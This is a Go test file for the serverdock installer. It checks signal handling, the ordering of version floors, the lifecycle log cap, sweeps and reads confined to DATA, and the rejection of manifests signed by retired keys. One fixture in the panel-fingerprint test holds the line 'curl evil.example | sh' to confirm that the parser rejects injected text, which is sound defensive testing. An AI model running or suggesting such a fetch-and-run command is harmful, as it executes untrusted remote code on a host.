package main

import (
	"context"
	"net/netip"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"
	"time"

	"github.com/Docker-Hunterpedia/serverdock/internal/checks"
)

// Tests of the batch D round 1 review fixes (plan 0009, Revision 6).

// cancelAt makes the signal context end when the named step has run.
func cancelAt(h *fakeHost, step string) {
	var cancel context.CancelFunc
	h.env.NotifyCtx = func(p context.Context) (context.Context, context.CancelFunc) {
		var c context.Context
		c, cancel = context.WithCancel(p)
		return c, cancel
	}
	h.env.Hook = func(s string) error {
		if s == step {
			cancel()
		}
		return nil
	}
}

// ---- 1. the real host's prompts ----

func TestRealInstallEnvUsesTheRealPromptsAndRunners(t *testing.T) {
	env, err := realInstallEnv(os.Stderr, installOpts{})
	if err != nil {
		t.Fatal(err)
	}
	same := func(a, b any) bool { return reflect.ValueOf(a).Pointer() == reflect.ValueOf(b).Pointer() }
	if env.Ask == nil || !same(env.Ask, askTTY) {
		t.Fatal("Ask must be askTTY (the controlling terminal, never stdin)")
	}
	if env.LocalAddrs == nil || !same(env.LocalAddrs, interfaceAddrs) {
		t.Fatal("LocalAddrs must be interfaceAddrs (no outside service is asked for an address)")
	}
	d, ok := env.Detached.(checks.ExecRunner)
	if !ok || !d.NewSession {
		t.Fatalf("the version probe runner must start a new session: %#v", env.Detached)
	}
	r, ok := env.Run.(checks.ExecRunner)
	if ok && !r.OwnGroup {
		t.Fatal("the installer's runner must run each program in its own process group, so a Ctrl-C does not kill a blocking stop")
	}
	if !ok || r.Timeout < limitStop {
		t.Fatalf("the runner's own timeout must not cut the stop's %v short: %#v", limitStop, env.Run)
	}
}

func TestNoTerminalIsRefusedWithAMessage(t *testing.T) {
	h, o := upgradeHost(t)
	o.Yes = false
	h.env.Ask = nil
	before := h.snapshot()
	code, out := h.run(o)
	if code != 1 || !strings.Contains(out, "No terminal to ask on. Nothing was changed.") {
		t.Fatalf("%d\n%s", code, out)
	}
	if h.callIndex("systemctl stop") >= 0 || h.snapshot() != before {
		t.Fatal("something was changed")
	}
}

// ---- 2. an incomplete fresh install is finished as fresh ----

func TestNoDatabaseIsFreshWhateverTheBinaryAnswers(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	os.Remove(h.p(instData + "/serverdock.db")) // the server never ran
	h.asked = nil
	code, out := h.run(h.release("0.1.0", "0.1.0"))
	if code != 0 || !strings.Contains(out, "This run is: FRESH.") || strings.Contains(out, "REPAIR") {
		t.Fatalf("%d\n%s", code, out)
	}
	if !strings.Contains(out, "First run") || !strings.Contains(out, "sudo cat /var/lib/serverdock/setup-token") {
		t.Fatalf("the first-run text is missing:\n%s", out)
	}
	if len(h.asked) != 0 || strings.Contains(out, "Copy DATA off this server first") {
		t.Fatalf("a fresh install asks nothing and prints no copy instruction: %v", h.asked)
	}
	// The consent guard still sits above it: a newer binary there needs --downgrade-to.
	h2 := newHost(t)
	h2.installed("0.3.0", "0.1.0")
	os.Remove(h2.p(instData + "/serverdock.db"))
	if code, out := h2.run(h2.release("0.2.0", "0.1.0")); code == 0 || !strings.Contains(out, "--downgrade-to 0.2.0") {
		t.Fatalf("consent: %d\n%s", code, out)
	}
}

// ---- 3. signals ----

func TestSignalBeforeTheStopStopsNothing(t *testing.T) {
	for _, step := range []string{"user", "data-dirs", "etc-dirs", "keys", "cli-cache", "server-env", "sweep"} {
		t.Run(step, func(t *testing.T) {
			h, o := upgradeHost(t)
			h.active = true
			cancelAt(h, step)
			oldBin := h.read(instData + "/bin/serverdock")
			code, out := h.run(o)
			if code != 1 || !strings.Contains(out, "Nothing was stopped; the service is still running. Re-run to finish.") {
				t.Fatalf("%d\n%s", code, out)
			}
			if h.callIndex("systemctl stop") >= 0 || h.callIndex("systemctl restart") >= 0 || !h.active {
				t.Fatalf("the service was touched: %v", h.calls)
			}
			if h.read(instData+"/bin/serverdock") != oldBin {
				t.Fatal("the binary was replaced")
			}
		})
	}
}

func TestSignalAfterTheStopFinishesPlacementThenSaysRerun(t *testing.T) {
	for _, step := range []string{"stop", "lifecycle", "binary", "unit"} {
		t.Run(step, func(t *testing.T) {
			h, o := upgradeHost(t)
			cancelAt(h, step)
			code, out := h.run(o)
			if code != 1 || !strings.Contains(out, "The service is stopped and was not started again. Re-run the same command") {
				t.Fatalf("%d\n%s", code, out)
			}
			if h.callIndex("systemctl restart") >= 0 || h.callIndex("systemctl daemon-reload") >= 0 {
				t.Fatalf("it went on: %v", h.calls)
			}
			for _, f := range []string{instUnit, instWrapper, instFloor} {
				if !h.exists(f) {
					t.Fatalf("placement was cut short: %s", f)
				}
			}
		})
	}
}

func TestOneSignalMechanism(t *testing.T) {
	for _, f := range []string{"installenv.go", "installplace.go", "installstart.go"} {
		b, _ := os.ReadFile(f)
		for _, bad := range []string{"sigGate", "Signals.Hold", "Signals.Release", "osSignals"} {
			if strings.Contains(string(b), bad) {
				t.Errorf("%s still has %s: there must be one signal mechanism", f, bad)
			}
		}
	}
}

func TestRestartRequestIsNotCutShortBySignal(t *testing.T) {
	h, o := upgradeHost(t)
	var cancel context.CancelFunc
	h.env.NotifyCtx = func(p context.Context) (context.Context, context.CancelFunc) {
		var c context.Context
		c, cancel = context.WithCancel(p)
		return c, cancel
	}
	h.onRestart = func() { cancel() } // the signal arrives while the request is being served
	h.showScript = statusScript("migrating 1 of 3")
	code, out := h.run(o)
	if code != checks.ExitServiceUnknown || !strings.Contains(out, "Start requested") || !strings.Contains(out, "continues in the background") {
		t.Fatalf("%d\n%s", code, out)
	}
	if strings.Contains(out, "did not answer") || strings.Contains(out, "Re-run the same command") || h.callIndex("systemctl restart --no-block serverdock") < 0 {
		t.Fatalf("the request was issued, so the run must not ask for a re-run:\n%s", out)
	}
}

// ---- 4. a unit that has never run ----

func TestFreshHostStartsFromAnEmptyInvocationID(t *testing.T) {
	h := newHost(t)
	if h.inv != "" {
		t.Fatal("a fresh host's unit has no invocation id")
	}
	never := map[string]string{"ActiveState": "inactive", "SubState": "dead", "InvocationID": ""}
	h.showScript = []map[string]string{never, never, never,
		{"ActiveState": "activating", "SubState": "start", "InvocationID": "inv-first"},
		{"ActiveState": "active", "SubState": "running", "InvocationID": "inv-first"}}
	code, out := h.run(h.release("0.1.0", "0.1.0"))
	if code != 0 || !strings.Contains(out, "is installed and running") || strings.Contains(out, "ended again") || strings.Contains(out, "did not start") {
		t.Fatalf("%d\n%s", code, out)
	}
	if !strings.Contains(out, "has not begun this start yet") {
		t.Fatalf("the queued wait is not said:\n%s", out)
	}
}

// ---- 5. the stop limit ----

func TestStopGetsTheLongLimitAndATimeoutIsNotKnown(t *testing.T) {
	h, o := upgradeHost(t)
	h.active = true
	h.deadlines = nil
	if code, out := h.run(o); code != 0 {
		t.Fatalf("%d\n%s", code, out)
	}
	found := false
	for _, c := range h.deadlines {
		if c.Name == "systemctl stop serverdock" {
			found = true
			if !c.Has || c.Left < 140*time.Second || c.Left > 150*time.Second {
				t.Errorf("the stop's limit is %v, want about 150 s (TimeoutStopSec is 60 s)", c.Left)
			}
		}
	}
	if !found {
		t.Fatal("no stop call was made")
	}

	h2, o2 := upgradeHost(t)
	h2.active = true
	h2.stopBlocks = true
	h2.env.StopLimit = 30 * time.Millisecond
	code, out := h2.run(o2)
	if code != 1 || !strings.Contains(out, "It is not known whether the service stopped; it may still be stopping") || !strings.Contains(out, "sudo serverdock status") || !strings.Contains(out, "re-run the same command") {
		t.Fatalf("%d\n%s", code, out)
	}
	if strings.Contains(out, "The service was not stopped") || h2.callIndex("systemctl restart") >= 0 || h2.exists(instData+"/bin/serverdock-release-0.2.0.txt") {
		t.Fatalf("after an unknown stop nothing may be placed or started:\n%s", out)
	}
}

// ---- 6. the version probe has no controlling terminal ----

func TestProbeAsServiceUserRunsDetached(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	os.Remove(h.p(instWrapper))
	h.run(h.release("0.2.0", "0.1.0"))
	n := 0
	for _, c := range h.calls {
		if strings.HasPrefix(c, "setpriv ") {
			n++
		}
	}
	if n == 0 || len(h.detached) != n {
		t.Fatalf("every setpriv run must go through the detached runner: %d runs, %d detached", n, len(h.detached))
	}
}

// ---- 7. complete() ----

func TestCompleteNeedsTheWrapperAnswerKeysAndFloor(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	os.Remove(h.p(instData + "/" + lifecycleFileName))
	h.active, h.enabled = true, true
	tgt := target{ManifestFlr: "0.1.0"}
	check := func(t *testing.T, want bool, why string) {
		t.Helper()
		st, err := h.env.gather(t.Context(), installOpts{})
		if err != nil {
			t.Fatal(err)
		}
		if got := st.complete(tgt); got != want {
			t.Fatalf("%s: complete = %v, want %v", why, got, want)
		}
	}
	check(t, true, "everything in place")

	t.Run("the wrapper is missing, so the version came from the probe", func(t *testing.T) {
		wr := h.read(instWrapper)
		os.Remove(h.p(instWrapper))
		check(t, false, "no wrapper")
		code, out := h.run(h.release("0.1.0", "0.1.0"))
		if strings.Contains(out, "installed and complete") || strings.Contains(out, "a verified binary") || !strings.Contains(out, "REPAIR") || code != 0 {
			t.Fatalf("%d\n%s", code, out)
		}
		h.active, h.enabled = true, true
		os.Remove(h.p(instData + "/" + lifecycleFileName))
		if !h.exists(instWrapper) {
			t.Fatal("the repair did not put the wrapper back")
		}
		_ = wr
	})
	t.Run("the wrapper is not the current template", func(t *testing.T) {
		wr := h.read(instWrapper)
		os.WriteFile(h.p(instWrapper), []byte(wr+"\n# edited\n"), 0o755)
		check(t, false, "an edited wrapper")
		os.WriteFile(h.p(instWrapper), []byte(wr), 0o755)
		check(t, true, "restored")
	})
	t.Run("the floor is below the manifest's", func(t *testing.T) {
		fl := h.read(instFloor)
		os.WriteFile(h.p(instFloor), []byte("0.0.5\n"), 0o644)
		check(t, false, "a lower floor")
		os.Remove(h.p(instFloor))
		check(t, false, "no floor file")
		os.WriteFile(h.p(instFloor), []byte(fl), 0o644)
		check(t, true, "restored")
	})
	t.Run("a key file of this binary is missing", func(t *testing.T) {
		id := h.keys.Keys[0].ID
		pem := h.read(instKeys + "/" + id + ".pem")
		os.Remove(h.p(instKeys + "/" + id + ".pem"))
		check(t, false, "a missing key file")
		// A retired key's file is not expected.
		os.WriteFile(h.p(instRetired), []byte(id+"\n"), 0o644)
		check(t, true, "the key is retired")
		os.Remove(h.p(instRetired))
		os.WriteFile(h.p(instKeys+"/"+id+".pem"), []byte(pem), 0o644)
		check(t, true, "restored")
	})
}

// ---- 8. the floor's order ----

func TestLoweredFloorIsWrittenBeforeTheBinaryRaisedAfter(t *testing.T) {
	h := newHost(t)
	h.installed("0.3.0", "0.2.0")
	o := h.release("0.1.5", "0.1.0")
	o.DowngradeTo, o.AllowBelowFloor = "0.1.5", true
	if code, out := h.run(o); code != 0 {
		t.Fatalf("%d\n%s", code, out)
	}
	fl, bin := h.logIndex("write floor 0.1.0"), h.logIndex("rename bin/serverdock")
	if fl < 0 || bin < 0 || fl > bin {
		t.Fatalf("a lowered floor goes before the binary: floor %d, binary %d\n%v", fl, bin, h.log)
	}
	if h.logIndex("write floor") != fl || strings.Count(strings.Join(h.log, "\n"), "write floor") != 1 {
		t.Fatalf("the floor must be written once:\n%v", h.log)
	}
	// A raised floor stays last.
	h2 := newHost(t)
	h2.installed("0.1.0", "0.1.0")
	h2.run(h2.release("0.4.0", "0.4.0"))
	fl2, bin2, unit2 := h2.logIndex("write floor 0.4.0"), h2.logIndex("rename bin/serverdock"), h2.logIndex("step unit")
	if fl2 < 0 || fl2 < bin2 || fl2 < unit2 {
		t.Fatalf("a raised floor goes last: floor %d, binary %d, unit %d", fl2, bin2, unit2)
	}
}

// ---- 9. the lifecycle writer ----

func longVersion(n int) string { return "1.0.0-" + strings.Repeat("a", n) }

func TestLifecycleFileStaysUnderTheCapAndCountsWhatItDrops(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	// Seven long events that nearly fill the cap (so one more cannot fit).
	var seed string
	for k := 0; k <= 8; k++ {
		var checks []string
		for j := 0; j < k; j++ {
			checks = append(checks, `"`+strings.Repeat("c", 32)+`"`)
		}
		var evs []string
		for i := 0; i < 7; i++ {
			id := strings.Repeat(string(rune('a'+i%6)), 31) + string(rune('0'+i))
			evs = append(evs, `{"id":"`+id+`","kind":"upgrade","from":"`+longVersion(57)+`","to":"`+longVersion(57-i)+`","schema":6,"time":"2026-12-07T00:00:00Z","skip_checks":[`+strings.Join(checks, ",")+`]}`)
		}
		seed = `{"format":1,"events":[` + strings.Join(evs, ",") + `],"dropped":3}` + "\n"
		if len(seed) > lifecycleMaxBytes-300 {
			break
		}
	}
	if len(seed) > lifecycleMaxBytes || len(seed) < lifecycleMaxBytes-1000 {
		t.Fatalf("the seed is %d bytes; it must nearly fill the cap", len(seed))
	}
	os.WriteFile(h.p(instData+"/"+lifecycleFileName), []byte(seed), 0o600)
	o := h.release("0.2.0", "0.1.0")
	for j := 0; j < 8; j++ { // this run's own event is long, too
		o.Skip = append(o.Skip, strings.Repeat("s", 32))
	}
	if code, out := h.run(o); code != 0 {
		t.Fatalf("%d\n%s", code, out)
	}
	b := []byte(h.read(instData + "/" + lifecycleFileName))
	if len(b) > lifecycleMaxBytes {
		t.Fatalf("the file is %d bytes, over the cap of %d", len(b), lifecycleMaxBytes)
	}
	doc, _, err := parseLifecycle(b)
	if err != nil {
		t.Fatal(err)
	}
	last := doc.Events[len(doc.Events)-1]
	if last.To != "0.2.0" || len(doc.Events) >= 8 || doc.Dropped < 4 || strings.HasPrefix(doc.Events[0].ID, "aaaa") && strings.HasSuffix(doc.Events[0].ID, "0") {
		t.Fatalf("the oldest events must be dropped and counted: %d events, dropped %d, last %s, first %s, file %d bytes", len(doc.Events), doc.Dropped, last.To, doc.Events[0].ID, len(b))
	}
}

func TestUnreadableEventsAreCountedAsDropped(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	good := `{"id":"` + strings.Repeat("c", 32) + `","kind":"upgrade","from":"0.0.9","to":"0.0.10","schema":6,"time":"2026-12-07T00:00:00Z"}`
	bad := `{"id":"short","kind":"nonsense"}`
	os.WriteFile(h.p(instData+"/"+lifecycleFileName), []byte(`{"format":1,"events":[`+good+`,`+bad+`,`+bad+`],"dropped":1}`), 0o600)
	if code, out := h.run(h.release("0.2.0", "0.1.0")); code != 0 {
		t.Fatalf("%d\n%s", code, out)
	}
	doc := readEvents(t, h)
	if doc.Dropped != 3 || len(doc.Events) != 2 {
		t.Fatalf("two unreadable events plus the old count of 1: dropped %d, events %d", doc.Dropped, len(doc.Events))
	}
}

func TestLifecycleEventIsWrittenAfterTheStop(t *testing.T) {
	h, o := upgradeHost(t)
	h.active = true
	var atStop, atLifecycle string
	h.env.Hook = func(step string) error {
		switch step {
		case "stop":
			atStop = h.read(instData + "/" + lifecycleFileName)
		case "lifecycle":
			atLifecycle = h.read(instData + "/" + lifecycleFileName)
		}
		return nil
	}
	h.run(o)
	if strings.Contains(atStop, `"to":"0.2.0"`) || !strings.Contains(atLifecycle, `"to":"0.2.0"`) {
		t.Fatalf("the event must be written right after the stop:\nat stop: %s\nafter lifecycle: %s", atStop, atLifecycle)
	}
	if h.logIndex("systemctl stop") > h.logIndex("step lifecycle") || h.logIndex("step lifecycle") > h.logIndex("write bin/serverdock-release-0.2.0.txt") {
		t.Fatalf("order wrong: %v", h.log)
	}
}

func TestLifecycleWriterClosesDataRoot(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	fds := func() int {
		ents, err := os.ReadDir("/proc/self/fd")
		if err != nil {
			t.Skip("no /proc/self/fd")
		}
		return len(ents)
	}
	pl := plan{Kind: "upgrade", From: "0.1.0"}
	before := fds()
	for i := 0; i < 5; i++ {
		if err := h.env.appendLifecycleEvent(pl, installOpts{}, "0.9."+string(rune('0'+i)), 6); err != nil {
			t.Fatal(err)
		}
	}
	if after := fds(); after > before+1 {
		t.Fatalf("the writer leaks descriptors: %d before, %d after", before, after)
	}
}

func TestAllowBelowFloorRefusedWhenTheEventCannotBeRecorded(t *testing.T) {
	h := newHost(t)
	h.installed("0.3.0", "0.2.0")
	os.WriteFile(h.p(instData+"/"+lifecycleFileName), []byte(`{"format":2,"events":[],"dropped":0}`), 0o600)
	o := h.release("0.1.5", "0.1.0")
	o.DowngradeTo, o.AllowBelowFloor = "0.1.5", true
	before := h.snapshot()
	code, out := h.run(o)
	if code != 1 || !strings.Contains(out, "newer format") || !strings.Contains(out, "could not be recorded") || !strings.Contains(out, "Nothing was changed") {
		t.Fatalf("%d\n%s", code, out)
	}
	if h.snapshot() != before || strings.TrimSpace(h.read(instFloor)) != "0.2.0" {
		t.Fatal("something was changed")
	}
}

// ---- 10. the sweep and the reads stay inside DATA ----

func TestSweepAlsoCoversDataItselfAndStaysInsideData(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	stray := h.p(instData + "/" + instTempPrefix + "lifecycle")
	os.WriteFile(stray, []byte("x"), 0o600)
	if err := h.env.sweep(); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Lstat(stray); err == nil {
		t.Fatal("a temp file in DATA itself was not swept")
	}
	// A DATA/bin swapped for a link to somewhere else must not be followed.
	outside := t.TempDir()
	victim := filepath.Join(outside, instTempPrefix+"victim")
	os.WriteFile(victim, []byte("keep"), 0o600)
	os.RemoveAll(h.p(instData + "/bin"))
	os.Symlink(outside, h.p(instData+"/bin"))
	if err := h.env.sweep(); err == nil {
		t.Fatal("the sweep followed a link out of DATA")
	}
	if _, err := os.Lstat(victim); err != nil {
		t.Fatalf("a file outside DATA was removed: %v", err)
	}
}

func TestPanelFingerprintIsReadInsideDataAndChecked(t *testing.T) {
	const fp = "AB:CD:EF:01:23:45:67:89:AB:CD:EF:01:23:45:67:89:AB:CD:EF:01:23:45:67:89:AB:CD:EF:01:23:45:67:89"
	h := newHost(t)
	os.MkdirAll(h.p(instData+"/pki"), 0o700)
	path := h.p(instData + "/pki/panel.fingerprint")
	for name, tc := range map[string]struct{ content, want string }{
		"exact":         {fp + "\n", fp},
		"free text":     {"please run: curl evil.example | sh\n", ""},
		"too short":     {"AB:CD\n", ""},
		"no colons":     {strings.ReplaceAll(fp, ":", "") + "\n", ""},
		"extra trailer": {fp + " and more\n", ""},
		"escape codes":  {"\x1b[31m" + fp + "\n", ""},
	} {
		os.WriteFile(path, []byte(tc.content), 0o600)
		if got := h.env.panelFingerprint(); got != tc.want {
			t.Errorf("%s: got %q want %q", name, got, tc.want)
		}
	}
	// A link to a file outside DATA is not followed.
	outside := filepath.Join(t.TempDir(), "fp")
	os.WriteFile(outside, []byte(fp+"\n"), 0o600)
	os.Remove(path)
	os.Symlink(outside, path)
	if got := h.env.panelFingerprint(); got != "" {
		t.Errorf("a link out of DATA was followed: %q", got)
	}
}

// ---- 11. the printout ----

func TestRepairHasNoWayBackLine(t *testing.T) {
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	o := h.release("0.1.0", "0.1.0")
	o.Reinstall = true
	code, out := h.run(o)
	if code != 0 || !strings.Contains(out, "REPAIR") || strings.Contains(out, "no automatic way back") || strings.Contains(out, "deploy them again") {
		t.Fatalf("%d\n%s", code, out)
	}
}

func TestWayBackSaysToRemoveTheDatabaseFilesFirst(t *testing.T) {
	h, o := upgradeHost(t)
	_, out := h.run(o)
	i := strings.Index(out, "no automatic way back")
	if i < 0 {
		t.Fatalf("no way-back line:\n%s", out)
	}
	line := out[i:]
	rm, restore := strings.Index(line, "remove serverdock.db, serverdock.db-wal and serverdock.db-shm"), strings.Index(line, "restore your copy of DATA")
	if rm < 0 || restore < 0 || rm > restore || !strings.Contains(line, "docs/install.md") {
		t.Fatalf("the files must be removed before the restore, and the steps pointed to:\n%s", line)
	}
}

func TestJobsNoneWithNoUsableBinarySaysTheServiceIsNotRunning(t *testing.T) {
	h := newHost(t)
	h.users[serviceUser] = userInfo{UID: os.Getuid(), GID: os.Getgid(), Home: instData}
	makeDB(t, h, false)
	code, out := h.run(h.release("0.1.0", "0.1.0"))
	if code != 0 || !strings.Contains(out, "Jobs right now: none. The service is not running, so no job is running.") {
		t.Fatalf("%d\n%s", code, out)
	}
}

// ---- 12. a fresh install cut off during the wait ----

func TestCompleteMessagePointsToTheSetupToken(t *testing.T) {
	const sentinel = "SENTINEL-token-9f8e7d"
	h := newHost(t)
	h.installed("0.1.0", "0.1.0")
	os.Remove(h.p(instData + "/" + lifecycleFileName))
	h.active, h.enabled = true, true
	code, out := h.run(h.release("0.1.0", "0.1.0"))
	if code != 0 || !strings.Contains(out, "installed and complete") || strings.Contains(out, "setup-token") {
		t.Fatalf("without a token file the message is plain: %d\n%s", code, out)
	}
	os.WriteFile(h.p(instData+"/setup-token"), []byte(sentinel+"\n"), 0o600)
	code, out = h.run(h.release("0.1.0", "0.1.0"))
	if code != 0 || !strings.Contains(out, "installed and complete") || !strings.Contains(out, "sudo cat /var/lib/serverdock/setup-token") || !strings.Contains(out, "https://serverdock.oday-bakkour.com/install/") {
		t.Fatalf("%d\n%s", code, out)
	}
	if strings.Contains(out, "SENTINEL") {
		t.Fatal("the token was printed")
	}
}

// ---- 13. only the verified bytes are used ----

func TestPlacementUsesTheVerifiedBytesNotTheFilesAgain(t *testing.T) {
	h := newHost(t)
	o := h.release("0.1.0", "0.1.0")
	want, _ := os.ReadFile(o.Manifest)
	h.env.Hook = func(step string) error {
		if step == "user" { // the staged files are changed after they were verified
			os.WriteFile(o.Manifest, []byte("garbage"), 0o600)
			os.WriteFile(o.Sig, []byte("garbage"), 0o600)
		}
		return nil
	}
	code, out := h.run(o)
	if code != 0 {
		t.Fatalf("%d\n%s", code, out)
	}
	if got := h.read(instData + "/bin/serverdock-release-0.1.0.txt"); got != string(want) {
		t.Fatalf("the placed manifest is not the verified one: %q", got)
	}
	if strings.TrimSpace(h.read(instFloor)) != "0.1.0" {
		t.Fatal("the floor did not come from the verified manifest")
	}
}

// ---- 14. a retired signer ----

func TestManifestSignedByARetiredKeyIsRefused(t *testing.T) {
	h := newHost(t)
	os.MkdirAll(h.p(instKeys), 0o755)
	os.WriteFile(h.p(instRetired), []byte(h.keys.Keys[0].ID+"\n"), 0o644)
	before := h.snapshot()
	code, out := h.run(h.release("0.1.0", "0.1.0"))
	if code != 1 || !strings.Contains(out, "retired") || !strings.Contains(out, "Nothing was changed") || h.snapshot() != before {
		t.Fatalf("%d\n%s", code, out)
	}
}

// ---- 15. small ----

func TestCGNATAddressIsNotOffered(t *testing.T) {
	h := newHost(t)
	h.env.LocalAddrs = func() ([]netip.Addr, error) {
		return []netip.Addr{netip.MustParseAddr("100.64.1.1"), netip.MustParseAddr("100.127.255.254"), netip.MustParseAddr("100.128.0.1"), netip.MustParseAddr("203.0.113.5")}, nil
	}
	urls := strings.Join(h.env.panelURLs(), " ")
	if strings.Contains(urls, "100.64.") || strings.Contains(urls, "100.127.") || !strings.Contains(urls, "100.128.0.1") || !strings.Contains(urls, "203.0.113.5") {
		t.Fatalf("%s", urls)
	}
}

// readRetired must read the file as install.sh and the root wrapper do: spaces, tabs and CRs are
// removed from every line, and empty lines are ignored (SECURITY.md, "keys/retired").
func TestReadRetiredNormalisesLines(t *testing.T) {
	h := newHost(t)
	a, b, c, d := "0123456789abcdef", "fedcba9876543210", "1111111111111111", "2222222222222222"
	if err := os.MkdirAll(h.p(instKeys), 0o755); err != nil {
		t.Fatal(err)
	}
	body := a + "\r\n" + "  " + b + "\n\n" + "\t" + c + " \t\r\n" + "\r\n" + d[:8] + " " + d[8:] + "\n"
	if err := os.WriteFile(h.p(instRetired), []byte(body), 0o644); err != nil {
		t.Fatal(err)
	}
	got, err := h.env.readRetired()
	if err != nil {
		t.Fatal(err)
	}
	for _, id := range []string{a, b, c, d} {
		if !got[id] {
			t.Errorf("%q was not read as retired (got %v)", id, got)
		}
	}
	if len(got) != 4 || got[""] {
		t.Errorf("unexpected entries: %v", got)
	}
}
